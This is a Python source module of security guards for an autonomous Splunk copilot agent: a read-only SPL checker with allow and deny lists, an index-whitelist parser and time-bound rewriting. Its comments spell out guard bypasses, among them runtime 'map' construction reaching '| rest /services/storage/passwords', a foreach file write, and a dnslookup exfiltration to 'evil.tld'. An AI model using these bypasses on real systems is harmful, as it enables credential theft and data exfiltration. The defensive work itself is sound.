# SPDX-License-Identifier: AGPL-3.0-only
# SPDX-FileCopyrightText: 2026 Anhui Reallysec Information Technology Ltd.
"""Pure guards shared across the agentic-tool subprocess boundary.

bin/tools.py runs as its own MCP stdio subprocess; copilot_agent launches it and
reads back what it did. Both sides need the same index-whitelist + trace logic,
so it lives here — with NO Splunk imports, so `python copilot_toolguard.py`
self-checks offline.

  * index whitelist — restrict the autonomous agent's own searches to a set of
    allowed indexes ([limits] agentic_index_whitelist). Empty = unrestricted
    (back-compat). Handed to the subprocess via env RST_COPILOT_TOOL_INDEXES.
  * tool trace — each tool appends one JSON line to the file at env
    RST_COPILOT_TOOL_TRACE; the launcher reads them and emits one audit event so
    operators can see exactly what the agent probed (index=_internal
    sourcetype=copilot:audit operation=agentic_tools).
"""

from __future__ import annotations

import json
import os
import re

# index=<name> tokens in an SPL string. Charset matches tools.SAFE_NAME so a
# value that would be rejected downstream isn't mistaken for an index here.
_INDEX_TOKEN = re.compile(r'\bindex\s*(?:==?|::)\s*"?([A-Za-z0-9_.:*-]+)"?', re.IGNORECASE)
_INDEX_IN = re.compile(r'\bindex"?\s+IN\s*\(([^)]*)\)', re.IGNORECASE)


# ---- read-only SPL guard ---------------------------------------------------
#
# The old guard was a denylist scanned over the pipe-delimited text. It was
# sound ONLY if the command names it looks for appear literally at a pipe
# boundary — which they need not: `| eval c="|"."rest ..." | map search="$c$"`
# builds `| rest ...` at runtime, a backtick macro hides any command, and a
# connector like `dbxquery` reaches an external DB. The MCP server runs these
# as the splunk-system-user session, so a bypass reads anything that account
# can — including `| rest /services/storage/passwords`.
#
# Two mechanisms close that, and they reinforce each other:
#   1. BAN runtime command-generation entirely: no `map`, no backtick macros.
#      Without these you cannot execute a command whose name is not literally
#      in the text, which is what makes (2) actually hold.
#   2. EVERY command, at a pipe or at the start of a [subsearch], must be on the
#      allowlist of read-only commands. A subsearch needs no leading pipe
#      (`append [rest ...]`), and a custom command from any other app can do
#      anything, so unknown means refused.
#
# Pure and offline: the self-check at the bottom is the test.

# Commands that write, notify, shell out, or read internal/privileged data.
# None is on _READ_ONLY either; listed so the refusal says "read-only" rather
# than "unknown".
_DENY = frozenset({
    "delete", "collect", "tscollect", "mcollect", "meventcollect", "summaryindex",
    "outputlookup", "outputcsv", "output", "sendemail", "sendalert",
    "script", "runshellscript", "external", "run", "crawl", "dump",
    "rest", "savedsearch", "loadjob", "fit",
    # runtime command-generation — the whole reason the old denylist leaked. foreach
    # pastes field names into its template: a field named `1 |outputlookup x.csv`
    # writes that file (confirmed on 10.6), and names can come from log data.
    "map", "foreach",
})

# Generating ("| cmd ...") commands a read-only search may START with. A search
# with no leading pipe is an implicit `search` and always allowed. Anything that
# leads with a pipe whose command is not here is refused, so a novel or unlisted
# source command cannot run even if it is not in _DENY.
_GEN_ALLOW = frozenset({
    "search", "tstats", "mstats", "metadata", "metasearch", "inputlookup",
    "makeresults", "from", "datamodel", "pivot", "union", "multisearch",
    "dbinspect", "typeahead", "gentimes", "eventcount", "tstatsrange",
    "inputcsv", "readinputcsv", "mcatalog", "set",
})

# Every command a read-only search may contain: Splunk's own generating,
# streaming and reporting commands that write nothing, send nothing and call no
# external system. Plus the MLTK readers of an already-fitted model.
_READ_ONLY = _GEN_ALLOW | frozenset("""
    abstract accum addcoltotals addinfo addtotals analyzefields anomalies anomalousvalue
    anomalydetection append appendcols appendpipe apply arules associate autoregress bin bucket
    bucketdir chart cluster cofilter concurrency contingency convert correlate dedup delta diff erex
    eval eventstats extract fieldformat fields fieldsummary filldown fillnull findtypes flatten
    folderize format fromjson gauge geom geomfilter geostats head highlight iconify
    iplocation join kmeans kv kvform localize localop lookup makecontinuous makemv mpreview
    msearch multikv mvcombine mvexpand noop nomv outlier outliers outputtext overlap predict rangemap
    rare redistribute regex relevancy reltime rename replace require return reverse rex rtorder
    sample score scrub searchtxn selfjoin setfields sichart sirare sistats sitimechart sitop sort
    spath stats strcat streamstats table tags tail timechart timewrap tojson top transaction
    transpose trendline typelearner typer uniq untable walklex where x11 xmlkv xmlunescape xpath
    xyseries
""".split())

# Lookups shipped with Splunk that call out: dnslookup sends the looked-up value
# to a DNS server, i.e. `eval clienthost=user.".evil.tld" | lookup dnslookup ...`
# hands the value to whoever runs evil.tld.
_EXTERNAL_LOOKUP = re.compile(r"\bdnslookup\b", re.IGNORECASE)
# `| from savedsearch:X`, `| union savedsearch:X`: runs SPL the guard can't see.
_SAVED_DATASET = re.compile(r"\bsavedsearch\s*:", re.IGNORECASE)
# `[index=main ...]` / `[sourcetype=x]`: a search term, not a command.
_SEARCH_FIELDS = frozenset({"index", "sourcetype", "source", "host", "eventtype", "tag"})

_SEG_CMD = re.compile(r'(?:^|\|)\s*([a-z][a-z0-9_]*)', re.IGNORECASE)
_WORD = re.compile(r"[^\s\x00|\[\]()\"'=,<>!]+")
_SUB = "\x00"  # stands in for a [subsearch] in the text of the segment around it


class _Segment:
    """One command with its arguments. `first`: starts its pipeline; `parent`:
    the command whose [ ] this pipeline sits in, None at the top level; `subs`:
    the pipelines in its own [ ]."""
    __slots__ = ("cmd", "text", "first", "parent", "subs")

    def __init__(self, text, first, parent, implicit, subs):
        self.text, self.first, self.parent, self.subs = text.strip(), first, parent, subs
        m = _WORD.match(self.text)
        self.cmd = m.group(0).lower() if m else ""
        if implicit or (first and self.cmd in _SEARCH_FIELDS):
            self.cmd = "search"


def _segments(spl, bare_escape=False):
    """Split SPL into _Segments at every | [ ] outside a "..." literal.

    An apostrophe is not a quote here: `user=o'brien | delete` must not hide the
    delete. `bare_escape`: whether \\" outside a literal is an escaped quote;
    callers judge both readings."""
    out, cur, stack = [], [], []
    subs, pipeline = [], []  # of the current segment; of the current pipeline
    first, parent = True, None
    implicit = True  # no leading pipe at the top level: a search
    inside = esc = False

    def close():
        nonlocal first, cur, implicit, subs
        seg = _Segment("".join(cur), first, parent, implicit and first and parent is None, subs)
        subs = []
        if seg.text:
            out.append(seg)
            pipeline.append(seg)
            first = False
        elif parent is None:
            implicit = False
        cur = []

    def pop():
        nonlocal cur, first, parent, subs, pipeline
        close()
        done = pipeline
        cur, first, parent, subs, pipeline = stack.pop()
        subs.append(done)

    for ch in spl or "":
        if esc:
            esc = False
        elif ch == "\\":
            esc = inside or bare_escape
        elif ch == '"':
            inside = not inside
        elif inside:
            pass
        elif ch == "|":
            close()
            continue
        elif ch == "[":
            m = _WORD.match("".join(cur).strip())
            stack.append((cur + [_SUB], first, parent, subs, pipeline))
            cur, first, parent, subs, pipeline = [], True, (m.group(0).lower() if m else ""), [], []
            continue
        elif ch == "]" and stack:
            pop()
            continue
        cur.append(ch)
    while stack:
        pop()
    close()
    return out


def _first_command(spl: str) -> str:
    """The leading command of an SPL string. '' for empty; 'search' when there
    is no leading pipe (implicit search)."""
    s = (spl or "").strip()
    if not s:
        return ""
    if not s.startswith("|"):
        return "search"
    m = _SEG_CMD.match(s)
    return (m.group(1).lower() if m else "")


def is_read_only(spl, allow_macros=False) -> tuple:
    """(ok, reason): whether SPL is safe to run read-only. Every command, at the
    top level and in every subsearch, must be a known read-only one; backtick
    macros, `dbx*` connectors, external lookups and saved-search datasets are
    refused.

    ``allow_macros`` is for a saved search an admin already schedules (ES rules
    are full of macros): the macros stay unchecked, the commands are checked.

    SECURITY: this IS a trust boundary for the MCP server and detection-rule
    deploy. It holds because `map` and backticks are banned, so no command can be
    assembled at runtime to dodge the literal-text checks."""
    if not spl or not spl.strip():
        return False, "empty spl"
    if allow_macros:
        spl = re.sub(r"`[^`]*`", " noop ", spl)
    # Backtick macros expand to arbitrary SPL the guard can't see.
    if "`" in spl:
        return False, "backtick macros are not allowed"
    if _open_quote(spl):  # what follows it can't be judged; Splunk refuses it too
        return False, "unbalanced quotes"

    for bare_escape in (False, True):
        for seg in _segments(spl, bare_escape):
            cmd = seg.cmd
            if cmd in _DENY:
                return False, "'%s' is not allowed (read-only)" % cmd
            if cmd.startswith("dbx"):
                return False, "'%s' (external connector) is not allowed" % cmd
            if seg.first and cmd.isdigit():
                continue  # 'items[0]' in a field name; no command is a number
            if cmd not in _READ_ONLY:
                return False, "'%s' is not a known read-only command" % (cmd or seg.text[:20].replace(_SUB, "[]"))
            if cmd in ("lookup", "inputlookup", "from") and _EXTERNAL_LOOKUP.search(seg.text):
                return False, "'dnslookup' (external lookup) is not allowed"
            if cmd in ("from", "union") and _SAVED_DATASET.search(seg.text):
                return False, "'%s savedsearch:' is not allowed (read-only)" % cmd

    # Second net, not quote-aware: a restored value like `x | delete` is refused
    # even as a literal. With the space, so the regex "create|delete" passes.
    for m in re.finditer(r"\|\s+([a-z]\w*)", spl.lower()):
        if m.group(1) in _DENY or m.group(1).startswith("dbx"):
            return False, "'%s' is not allowed (read-only)" % m.group(1)

    # Leading command must be a known read-only generator (or implicit search).
    first = _first_command(spl)
    if first not in _GEN_ALLOW and not (allow_macros and first == "noop"):
        return False, "search must start with a read-only command, not '%s'" % first

    return True, ""


def parse_indexes(raw) -> set:
    return {s.strip().lower() for s in (raw or "").split(",") if s.strip()}


def index_allowed(index, whitelist) -> bool:
    if not whitelist:
        return True  # empty whitelist = unrestricted
    return (index or "").strip().lower() in whitelist


def spl_indexes(spl) -> set:
    out = {m.group(1).lower() for m in _INDEX_TOKEN.finditer(spl or "")}
    for m in _INDEX_IN.finditer(spl or ""):
        out |= _in_values(m.group(1))
    return out


def _in_values(listed) -> set:
    return {v.strip('"\'').lower() for v in re.split(r"[\s,]+", listed) if v.strip('"\'')}


# One search term: field<op>value (value quoted or bare), a call like TERM(...),
# a "phrase", a paren, or a word.
_TERM = re.compile(r'''
    (?P<field>"(?:\\.|[^"\\])*"|[^\s()"=<>!,:]+)\s*(?P<op>::|[=<>!]=?)\s*(?P<value>"(?:\\.|[^"\\])*"|[^\s()",]*)
  | (?P<list>[^\s()"=<>!,]+)\s+IN\s*\((?P<values>[^)]*)\)
  | (?P<call>(?!(?:NOT|AND|OR)\()[^\s()"]+\([^)]*\))
  | (?P<word>"(?:\\.|[^"\\])*"|[()]|[^\s()",]+)
''', re.IGNORECASE | re.VERBOSE)


def _confined(text, whitelist) -> bool:
    """Whether a search expression can only match events of whitelisted indexes:
    an AND needs one index term from the whitelist, an OR needs it in every
    branch, and a NOT (or index!=) confines nothing. As in Splunk, OR binds
    tighter than AND."""
    terms = list(_TERM.finditer(text))
    pos = 0

    def word():
        return (terms[pos].group("word") or "") if pos < len(terms) else None

    def unary():
        nonlocal pos
        if word() is None or word() == ")":
            return False
        if word().upper() == "NOT":
            pos += 1
            unary()
            return False
        t = terms[pos]
        pos += 1
        if t.group("word") == "(":
            ok = expr()
            if word() != ")":
                return False
            pos += 1
            return ok
        if t.group("field"):
            return (t.group("field").lower() == "index" and t.group("op") in ("=", "==", "::")
                    and t.group("value").strip('"').lower() in whitelist)
        if t.group("list"):
            values = _in_values(t.group("values"))
            return t.group("list").lower() == "index" and bool(values) and values <= whitelist
        return False

    def either():
        nonlocal pos
        ok = unary()
        while word() is not None and word().upper() == "OR":
            pos += 1
            ok = unary() and ok
        return ok

    def expr():
        nonlocal pos
        ok = False
        while word() is not None and word() != ")":
            if word().upper() == "AND":
                pos += 1
                continue
            ok = either() or ok
        return ok

    ok = expr()
    return ok and pos >= len(terms)


# Commands that read events or index metadata when they start a pipeline.
_EVENT_SOURCES = frozenset({
    "search", "metasearch", "tstats", "mstats", "mcatalog", "msearch", "mpreview", "metadata",
    "dbinspect", "eventcount", "walklex", "typeahead", "datamodel", "pivot", "from", "searchtxn",
})


_PLAIN_NAMES = re.compile(r"(?:fields|table)\s+(?:\+\s*)?([A-Za-z_][\w.]*(?:[\s,]+[A-Za-z_][\w.]*)*)", re.IGNORECASE)
_PLAIN_RENAME = re.compile(r"[\w.]+\s+as\s+([A-Za-z_][\w.]*)(?:\s*,\s*|\s+|$)", re.IGNORECASE)


def _plain_terms(pipeline) -> bool:
    """Whether a [subsearch] inside a search hands back only quoted field="value"
    terms. Splunk pastes a field named search or query, and whatever `return` gives,
    as is: `zzz) OR (index=_internal` then leaves the parentheses around it."""
    raw = {"search", "query"}
    for seg in reversed(pipeline):
        if seg.cmd in ("dedup", "head", "sort") or seg.text.lower() == "format":
            continue
        if seg.cmd == "rename":
            args = seg.text[len("rename"):].strip()
            if _PLAIN_RENAME.sub("", args) or raw & {n.lower() for n in _PLAIN_RENAME.findall(args)}:
                return False
            continue
        m = _PLAIN_NAMES.fullmatch(seg.text)
        return bool(m) and not raw & set(re.split(r"[\s,]+", m.group(1).lower()))
    return False


def _unconfined(seg, whitelist) -> bool:
    if seg.cmd == "union":
        return bool(re.search(r"\bdatamodel\s*:", seg.text, re.IGNORECASE))
    # appendpipe runs its [ ] on the rows already found
    if not seg.first or seg.cmd not in _EVENT_SOURCES or (
            seg.cmd == "search" and seg.parent == "appendpipe"):
        return False
    if not all(_plain_terms(p) for p in seg.subs):
        return True
    text = seg.text
    if seg.cmd == "from" and re.search(r"\b(?:input)?lookup\s*:", text, re.IGNORECASE):
        return False
    if seg.cmd in ("tstats", "mstats", "mcatalog"):
        bare = re.sub(r'"(?:\\.|[^"\\])*"', lambda m: "_" * len(m.group(0)), text)
        m = re.search(r"\bwhere\b(.*?)(?=\b(?:group)?by\b|$)", bare, re.IGNORECASE | re.DOTALL)
        text = text[m.start(1):m.end(1)] if m else ""
    return not _confined(text, whitelist)


def unscoped_search(spl, whitelist) -> bool:
    """True when a whitelist is in force but some search in the SPL (the main one
    or a subsearch, each on its own) is not held to it by an index term, or takes
    raw text from a subsearch (_plain_terms).

    disallowed_indexes() alone only rejects explicitly-named foreign indexes, so
    `search sourcetype=x | head 5` slipped through and ran against every index
    the analyst can read — the whitelist was silently a no-op for exactly the
    query shape an LLM writes most often. Empty whitelist => unrestricted, so
    this is False and nothing changes."""
    if not whitelist:
        return False
    return not spl_indexes(spl) or any(
        _unconfined(seg, whitelist) for esc in (False, True) for seg in _segments(spl, esc))


def names_no_index(spl) -> bool:
    """True for a plain search (implicit or `search …`) with no index= and no
    `index IN (…)` anywhere: Splunk then searches the user's default indexes
    only. Generating commands (| tstats, | metadata, | inputlookup, …) are
    False; they don't take index= that way."""
    if _first_command(spl) != "search":
        return False
    return not spl_indexes(spl)


def disallowed_indexes(spl, whitelist) -> list:
    """Indexes an SPL references that the whitelist does NOT permit. Empty
    whitelist => nothing disallowed. A wildcard (index=*) is treated like any
    other name: '*' is disallowed unless explicitly whitelisted, so the agent
    can't scan every index."""
    if not whitelist:
        return []
    return sorted(spl_indexes(spl) - whitelist)


# earliest=/latest= (and _index_*) with an ISO-8601 value. Splunk's time
# modifiers don't take ISO: 10.4.1 via REST oneshot (rc10) FATALs with "Invalid
# value … for time term 'earliest'"; older notes (rc1–rc7) recorded 0 hits on
# some search path instead. Models write it all the time. ASCII word boundaries: zh prose glues CJK on either
# side ("时间earliest=…至latest=…"), and CJK is \w; nor in a URL or query
# string (uri=/a?earliest=…&latest=…). A value opened with " is
# only taken when the " closes right after it ("2026-10-01 x" stays as is).
# Sentence punctuation may follow, but not a .digit (2026.5 isn't a date).
_BOUND_KEY = r'(?<![A-Za-z0-9_./?&=])((?:_index_)?(?:earliest|latest))(\s*=\s*)(")?'
_BOUND_END = r'(?(3)")(?![A-Za-z0-9_:/+-]|\.\d)'
# The time may follow T or whitespace (as for %m/%d/%Y below), hour 1-2 digits.
_ISO = (r'(\d{4})-(\d{2})-(\d{2})(?:(?:T|%s)(\d{1,2}):(\d{2})(?::(\d{2})(?:\.\d+)?)?)?'
        r'(Z|[+-]\d{2}:?\d{2})?')
_ISO_MODIFIER = re.compile(_BOUND_KEY + _ISO % r"\s+" + _BOUND_END, re.IGNORECASE)
_ISO_PROSE = re.compile(_BOUND_KEY + _ISO % r"[ \t]+" + _BOUND_END, re.IGNORECASE)
# %m/%d/%Y without its :%H:%M:%S part. Measured on 10.4.1: date-only (rc10:
# "Invalid value "10/01/2026" for time term 'earliest'") and a space before the
# time ("10/01/2026 00:00:00") are FATAL; 10/01/2026:00:00:00 (10/1/2026 too),
# quoted or not, runs. A time after whitespace is joined in, quoted or not:
# unquoted, leaving it would search midnight plus a stray "14:30:00" term. In
# SPL a newline is whitespace like any other; in prose (_MDY_PROSE) the next
# line is other text, so the date gets midnight and that line stays as is. An
# impossible date or time (25:00) is left as written: Splunk then rejects it
# loudly, where any guess could search the wrong window. A two-digit year is
# FATAL too, but its century is a guess: left as is.
_MDY = r'(\d{1,2})/(\d{1,2})/(\d{4})(?:(?::|%s)(\d{1,2}):(\d{2})(?::(\d{2}))?)?'
_MDY_MODIFIER = re.compile(_BOUND_KEY + _MDY % r"\s+" + _BOUND_END, re.IGNORECASE)
_MDY_PROSE = re.compile(_BOUND_KEY + _MDY % r"[ \t]+" + _BOUND_END, re.IGNORECASE)
# After a rewritable value, more time-shaped text means the join didn't take it
# all: "10/01/2026 14:30:00.000", "… 14:30:00Z", "… 2:30 PM", "… 14:30 +0800".
# Rewriting the part that matched would search midnight or the wrong hour plus
# a stray term, silently (10.4.1 FATALs on the original): left as written.
# Also "… GMT+8", "… UTC-08:00", "… 14.30", "… noon", "… -0800x". A word token
# (AM, Z, GMT+8, noon) must end there: Z* / Z-score / AM-PM are search terms,
# and the date before them still gets its midnight. A dotted time must not run
# on (10.20.30.40 is an IP term); a lone 10.20 / 4.20 is still taken as a
# time, deliberately: it may be one, and a loud refusal is the safe side.
# Offsets are 2 or 4 digits (-08, +0800, -08:00): a 4-digit one only needs no
# digit after it (-0800x), a 2-digit one no word char or @ (-24h@h, +44x and
# -100 are terms). Whatever is left as written, run_spl's bad_time_bound then
# refuses (the date alone is no Splunk time).
_TIME_LEFTOVER = (r"(?:\d{1,2}:\d|\d{1,2}\.\d{2}(?![\d.\w])|[+-]\d{4}(?!\d)|[+-]\d{2}(?![\w@])"
                  r"|(?:[AP]\.?M|(?:UTC|GMT)(?:[+-]\d{1,2}(?::?\d{2})?)?|Z|noon|midnight)"
                  r"(?=\s|$|[,.;)|，。；）]))")
_LEFTOVER = re.compile(r"\s+" + _TIME_LEFTOVER, re.IGNORECASE)
_LEFTOVER_PROSE = re.compile(r"[ \t]+" + _TIME_LEFTOVER, re.IGNORECASE)


# Commands whose earliest=/latest= are time modifiers. Elsewhere (eval, where,
# rex, …) the same text is a field or a string and must stay as written.
_TIME_MODIFIER_CMDS = {"search", "tstats", "mstats", "mcatalog"}  # mcatalog: in its where clause
# The base search (start of the SPL or of a [ … ] subsearch) takes any terms
# before its bounds: `error earliest=…`, `"failed password" earliest=…`. Only
# a snippet that starts with one of these commands, written without its pipe
# (`where earliest="…"` in a backtick span, `[inputlookup …]`), is not a search.
_NOT_SEARCH_START = frozenset({
    "eval", "where", "rex", "regex", "rename", "fields", "table", "stats", "eventstats",
    "streamstats", "chart", "timechart", "sort", "dedup", "lookup", "inputlookup",
    "makeresults", "fillnull", "spath", "convert", "bin", "bucket", "head", "tail",
    "top", "rare", "transaction", "join", "append", "appendcols", "return", "format",
    "replace", "fieldformat", "strcat", "outputlookup", "collect", "map",
    "xyseries", "untable", "mvexpand", "makemv", "mvcombine", "nomv", "filldown",
    "inputcsv", "outputcsv", "savedsearch", "loadjob", "sistats", "sichart", "sitimechart",
    "appendpipe", "foreach", "iplocation", "addinfo", "addtotals", "transpose",
    "fieldsummary", "tojson", "trendline", "delta", "accum", "geostats", "predict",
    "cluster", "rangemap", "sendemail", "rest", "metadata", "gentimes", "dbinspect",
    "eventcount", "union", "set",
    # Not listed, their searches carry real bounds: datamodel, from, pivot,
    # multisearch (and tstats / mstats / mcatalog, _TIME_MODIFIER_CMDS).
})


def _time_modifier_context(spl: str, pos: int, prose: bool = False) -> bool:
    """True when ``pos`` sits outside any "…" literal, in a search-like command:
    the implicit leading search, a ``[ … ]`` subsearch (the outer search resumes
    after its ]), or | search/tstats/mstats. A base search may start with any
    terms (`error earliest=…`); one led by a _NOT_SEARCH_START command is not one.
    A ```…``` SPL comment is skipped, | [ " inside it included (_clause_ids).
    ``prose``: ``spl`` is a line of free text with SPL written inline ("SPL →
    index=* … earliest=…"); before its first pipe any words may precede. There
    ``` is a markdown fence, not a comment."""
    in_quote = esc = in_comment = False
    stack = [("", 0)]  # (boundary, segment start) per [ … ] level
    i = 0
    while i < pos:
        ch = spl[i]
        i += 1
        if not prose and not in_quote and spl.startswith("```", i - 1):
            in_comment = not in_comment
            i += 2
        elif in_comment:
            pass
        elif esc:
            esc = False
        elif ch == "\\":
            esc = True
        elif ch == '"':
            in_quote = not in_quote
        elif in_quote:
            continue
        elif ch == "[":
            stack.append(("[", i))
        elif ch == "|":
            stack[-1] = ("|", i)
        elif ch == "]" and len(stack) > 1:
            stack.pop()
    if in_quote or in_comment:
        return False
    boundary, seg = stack[-1]
    words = (spl[seg:pos] if prose else _SPL_COMMENT.sub(" ", spl[seg:pos])).split()
    cmd = words[0].lower() if words else ""
    if boundary == "|":
        return cmd in _TIME_MODIFIER_CMDS
    return prose or cmd not in _NOT_SEARCH_START


_SPL_COMMENT = re.compile(r"```.*?```", re.DOTALL)


def _open_quote(text: str) -> bool:
    """True when ``text`` ends inside a "…" literal."""
    inside = esc = False
    for ch in text:
        if esc:
            esc = False
        elif ch == "\\":
            esc = True
        elif ch == '"':
            inside = not inside
    return inside


def splunk_time_modifiers(spl: str, prose: bool = False) -> str:
    """Rewrite ISO-8601 and partial %m/%d/%Y earliest=/latest= values into
    forms Splunk accepts (a date alone gets 00:00:00). With
    an offset (or Z) the instant is exact, so it becomes epoch; without one it
    becomes %m/%d/%Y:%H:%M:%S, which Splunk reads in the user's timezone — the
    same reading a naive ISO string would get from an analyst. Only real time
    modifiers are touched: not inside a "…" literal, not in eval/where/…
    ``prose``: free text; each line is judged on its own (_time_modifier_context),
    except that inside a ``` fence a "…" literal left open on an earlier line
    is still open."""
    import datetime as dt

    def in_context(m):
        text, pos = m.string, m.start()
        if prose:
            line = text.rfind("\n", 0, pos) + 1
            before = text[:line]
            opened = ""
            if before.count("```") % 2:  # inside a fence: carry the quote state
                fence = before.find("\n", before.rfind("```")) + 1
                opened = '"' if _open_quote(before[fence:line] if fence else "") else ""
            text, pos = opened + text[line:], pos - line + len(opened)
        # In prose ``` is a markdown fence (handled above), not an SPL comment.
        ids = _clause_ids(text, comments=not prose)
        if ids[pos] < 0 or ids[pos] in _timeformat_clauses(text, ids):
            return False
        return _time_modifier_context(text, pos, prose) and not leftover.match(m.string, m.end())

    leftover = _LEFTOVER_PROSE if prose else _LEFTOVER

    def fix(m):
        if not in_context(m):
            return m.group(0)
        key, eq, _q, y, mo, d, h, mi, s, tz = m.groups()
        try:
            t = dt.datetime(int(y), int(mo), int(d), int(h or 0), int(mi or 0), int(s or 0))
            if not tz:
                return f"{key}{eq}{t.strftime('%m/%d/%Y:%H:%M:%S')}"
            off = 0
            if tz.upper() != "Z":
                hhmm = tz[1:].replace(":", "")
                off = (int(hhmm[:2]) * 60 + int(hhmm[2:])) * (1 if tz[0] == "+" else -1)
            t = t.replace(tzinfo=dt.timezone(dt.timedelta(minutes=off)))
        except ValueError:
            return m.group(0)  # not a real date/offset: leave it for Splunk to reject
        return f"{key}{eq}{int(t.timestamp())}"

    def fix_mdy(m):
        if not in_context(m):
            return m.group(0)
        key, eq, _q, mo, d, y, h, mi, s = m.groups()
        try:
            t = dt.datetime(int(y), int(mo), int(d), int(h or 0), int(mi or 0), int(s or 0))
            return f"{key}{eq}{t.strftime('%m/%d/%Y:%H:%M:%S')}"
        except ValueError:
            return m.group(0)

    iso, mdy = (_ISO_PROSE, _MDY_PROSE) if prose else (_ISO_MODIFIER, _MDY_MODIFIER)
    return mdy.sub(fix_mdy, iso.sub(fix, spl or ""))


# SPL handed to the analyst (not run by us): the same ISO rewrite run_spl does,
# and no dangling pipe. rc7: recommendations carried `earliest=2026-10-12T11:59:40`
# (then recorded as 0 hits; rc10 on 10.4.1 via REST oneshot: FATAL "Invalid
# value") and `… | eval host="x" |` (fails as soon as anything is appended).
# Epoch and m/d/Y:H:M:S run.
_SPL_KEYS = ("spl", "search", "query", "optimized_spl")
_TICKED = re.compile(r"`([^`\n]+)`")
_TRAILING_PIPE = re.compile(r"(?:\s*\|)+\s*$")
# A backtick span in prose is SPL-shaped when it starts like a search or names a
# time bound; only then is its dangling pipe dropped ("the `|` operator", a
# PowerShell `Get-Process |` stay as written).
_SPL_START = re.compile(r"\s*(?:index\s*=|sourcetype\s*=|search\s|\||tstats\s)", re.I)
_SPL_BOUND = re.compile(r"(?<![\w.])(?:earliest|latest)\s*=", re.I)
# rc12: advice written `| index=rst_wp sourcetype=… earliest=…` — a search term
# where a command belongs, which Splunk rejects ("Unknown search command
# 'index'"). Only at the snippet's start; `| tstats`, `| search index=` are commands.
_LEAD_PIPE = re.compile(r"\|\s*(?=(?:index|sourcetype|source|host|earliest|latest|eventtype|tag)\s*=|\")", re.I)
# In prose only before `index=`: _PROSE_SPL finds an unpiped run only from
# `index=`, so dropping the pipe before `sourcetype=` would hide the snippet's
# head from advice_spl (and the splcheck), leaving just its `| stats …` tail.
_LEAD_PIPE_PROSE = re.compile(r"\|\s*(?=index\s*=)", re.I)


def tidy_spl(spl):
    """Display form of one SPL string: Splunk-readable time bounds, no trailing |.
    Exactly run_spl's rewrite: an ISO bound with an offset / Z becomes epoch (the
    same instant); a naive ISO bound becomes m/d/Y:H:M:S with the wall clock
    kept as written, which Splunk reads in the searching user's zone — the same
    reading the analyst would give the naive ISO value. A `| ` before a leading
    search term is dropped (_LEAD_PIPE). Placeholders (`x#N`) and everything
    else are untouched."""
    if not isinstance(spl, str) or not spl.strip():
        return spl
    lead = _LEAD_PIPE.match(spl.lstrip())
    out = splunk_time_modifiers(spl.lstrip()[lead.end():] if lead else spl)
    if out.rstrip().endswith("|"):
        out = _TRAILING_PIPE.sub("", out) or out  # never reduce it to nothing
    return out


def tidy_spl_in_text(text, prose=True):
    """tidy_spl inside `backtick` spans of free text (recommendations); outside
    them (``prose``) only the ISO time bounds, since models also write SPL
    inline without backticks (rc9: "SPL → index=* … earliest=2026-10-13T05:46:42+00:00 …").
    A date in prose that isn't a bound's value stays as written."""
    if not isinstance(text, str):
        return text
    parts = _TICKED.split(text)  # even: prose, odd: a backtick span's body
    for i, part in enumerate(parts):
        if i % 2 == 0:
            if prose:
                m = _PROSE_SPL.search(part)
                lead = m and _LEAD_PIPE_PROSE.match(part, m.start())
                if lead:  # the SPL run advice_spl would take starts `| index=`
                    part = part[:lead.start()] + part[lead.end():]
            parts[i] = splunk_time_modifiers(part, prose=True) if prose else part
        elif _SPL_START.match(part) or _SPL_BOUND.search(part):
            parts[i] = f"`{tidy_spl(part)}`"
        else:
            parts[i] = f"`{splunk_time_modifiers(part)}`"
    return "".join(parts)


_BOUND_ANY = re.compile(r"(?<![A-Za-z0-9_./?&=])((?:_index_)?(?:earliest|latest))\s*=", re.IGNORECASE)
_TIMEFORMAT = re.compile(r"(?<![A-Za-z0-9_./?&=])timeformat\s*=", re.IGNORECASE)


def _clause_ids(spl: str, comments: bool = True) -> list:
    """Per character of ``spl``: the id of the search clause it sits in (a pipe
    segment; a [ … ] subsearch is its own, the outer clause resumes after its ]),
    or -1 inside a "…" literal, -2 inside (``comments``) a ```…``` SPL comment."""
    ids, stack, n = [], [0], 0
    in_quote = esc = in_comment = False
    i = 0
    while i < len(spl):
        if comments and not in_quote and spl.startswith("```", i):
            in_comment = not in_comment
            ids += [-2] * 3
            i += 3
            continue
        ch = spl[i]
        if in_comment:
            pass
        elif esc:
            esc = False
        elif ch == "\\":
            esc = True
        elif ch == '"':
            in_quote = not in_quote
        elif in_quote:
            pass
        elif ch in "[|":
            n += 1
            if ch == "[":
                stack.append(n)
            else:
                stack[-1] = n
        elif ch == "]" and len(stack) > 1:
            stack.pop()
        ids.append(-2 if in_comment else -1 if in_quote or ch == '"' else stack[-1])
        i += 1
    return ids


def _timeformat_clauses(spl: str, ids: list) -> set:
    """Clauses holding a real timeformat= modifier. Their bounds are in that
    custom format (10.4.1: `timeformat=%Y-%m-%d earliest=2026-10-01` runs, the
    same clause with 10/01/2026:00:00:00 is FATAL), so the rewrite and
    bad_time_bound leave them alone."""
    return {ids[m.start()] for m in _TIMEFORMAT.finditer(spl)
            if ids[m.start()] >= 0 and _time_modifier_context(spl, m.start())}


def duplicate_time_bound(spl: str) -> str:
    """The earliest/latest (or _index_*) key given twice in one search clause,
    else ''. Splunk takes the last value without a word (10.4.1: a date-only
    earliest then a full one returned 0 events), so for our own searches a
    duplicate is an evidence error. OR branches share the clause: Splunk applies
    one time range per search (10.4.1: `(… earliest=-24h) OR (… earliest=-1h)`
    returned 77 events for a -1h branch whose true count is 0, with only a
    "might be incorrect" warning). A clause is a pipe segment; a [ … ]
    subsearch is its own, and the outer clause resumes after its ]. Only real
    time modifiers count (_time_modifier_context), not eval/where, "…" or a
    ```…``` comment."""
    spl = spl or ""
    ids = _clause_ids(spl)
    seen = set()
    for m in _BOUND_ANY.finditer(spl):
        clause, key = ids[m.start()], m.group(1).lower()
        if clause < 0 or not _time_modifier_context(spl, m.start()):
            continue
        if (clause, key) in seen:
            return key
        seen.add((clause, key))
    return ""


# Values run_spl's oneshot takes for a time modifier: epoch (0 included),
# %m/%d/%Y:%H:%M:%S, now, and relative / snapped forms (-24h@h, @d, +1d).
# Real-time (rt, rt-5m, rtnow) is FATAL there (10.4.1), as is '-24h'. A macro
# or $token$ value is captured whole so the refusal quotes it as written.
_BOUND_VALUE = re.compile(r'(?<![A-Za-z0-9_./?&=])((?:_index_)?(?:earliest|latest))\s*=\s*'
                          r'("[^"]*"|`[^`]*`|[^\s()\[\]|"`]*)', re.IGNORECASE)
